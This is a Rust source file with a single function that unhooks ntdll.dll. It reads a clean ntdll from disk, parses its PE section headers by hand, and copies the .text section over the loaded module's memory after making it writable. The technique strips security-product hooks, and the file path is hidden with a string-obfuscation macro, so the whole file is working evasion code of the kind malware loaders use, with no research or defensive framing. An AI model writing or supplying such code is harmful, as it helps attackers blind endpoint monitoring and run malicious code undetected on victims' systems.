use std::ffi::c_void;
use windows::{
    core::s,
    Win32::System::LibraryLoader::GetModuleHandleA,
    Win32::System::Memory::{
        VirtualProtect, PAGE_EXECUTE_READWRITE, PAGE_PROTECTION_FLAGS,
    },
};

/// Load a fresh ntdll.dll from disk and overwrite the .text section of the hooked one.
pub unsafe fn unhook_ntdll() -> Result<(), Box<dyn std::error::Error>> {
    let path = obfstr::obfstr!("C:\\Windows\\System32\\ntdll.dll").to_string();
    let file_bytes = std::fs::read(&path)?;

    // Minimal PE parsing to find the .text section without relying on windows bindings.
    if file_bytes.len() < 0x40 {
        return Err("ntdll.dll too small".into());
    }

    // e_lfanew is a 4-byte value at offset 0x3c
    let e_lfanew = u32::from_le_bytes(file_bytes[0x3c..0x40].try_into().unwrap()) as usize;
    if file_bytes.len() < e_lfanew + 4 + 20 {
        return Err("ntdll.dll truncated or invalid".into());
    }

    let file_header_offset = e_lfanew + 4; // skip "PE\0\0" signature
    let number_of_sections = u16::from_le_bytes(
        file_bytes[file_header_offset + 2..file_header_offset + 4]
            .try_into()
            .unwrap(),
    ) as usize;

    let size_of_optional = u16::from_le_bytes(
        file_bytes[file_header_offset + 16..file_header_offset + 18]
            .try_into()
            .unwrap(),
    ) as usize;

    let first_section_offset = e_lfanew + 4 + 20 + size_of_optional;
    const IMAGE_SECTION_HEADER_SIZE: usize = 40;

    let mut found: Option<(usize, usize, usize)> = None; // (VirtualAddress, SizeOfRawData, PointerToRawData)
    for i in 0..number_of_sections {
        let off = first_section_offset + i * IMAGE_SECTION_HEADER_SIZE;
        if file_bytes.len() < off + IMAGE_SECTION_HEADER_SIZE {
            return Err("ntdll.dll truncated section headers".into());
        }

        let name_bytes = &file_bytes[off..off + 8];
        let name = std::str::from_utf8(name_bytes).unwrap_or("").trim_end_matches('\0');
        if name.starts_with(".text") {
            let virtual_address = u32::from_le_bytes(file_bytes[off + 12..off + 16].try_into().unwrap()) as usize;
            let size_of_raw = u32::from_le_bytes(file_bytes[off + 16..off + 20].try_into().unwrap()) as usize;
            let pointer_to_raw = u32::from_le_bytes(file_bytes[off + 20..off + 24].try_into().unwrap()) as usize;
            found = Some((virtual_address, size_of_raw, pointer_to_raw));
            break;
        }
    }

    let (virtual_address, size, pointer_to_raw) = found.ok_or("no .text section")?;

    let ntdll_base = GetModuleHandleA(s!("ntdll.dll"))
        .map_err(|e| format!("GetModuleHandleA failed: {e:?}"))?
        .0 as *mut u8;

    let dest = ntdll_base.add(virtual_address);
    let src = file_bytes.as_ptr().add(pointer_to_raw);

    let mut old: PAGE_PROTECTION_FLAGS = Default::default();
    VirtualProtect(dest as *const c_void, size, PAGE_EXECUTE_READWRITE, &mut old)?;

    std::ptr::copy_nonoverlapping(src, dest, size);

    VirtualProtect(dest as *const c_void, size, old, &mut old)?;
    Ok(())
}
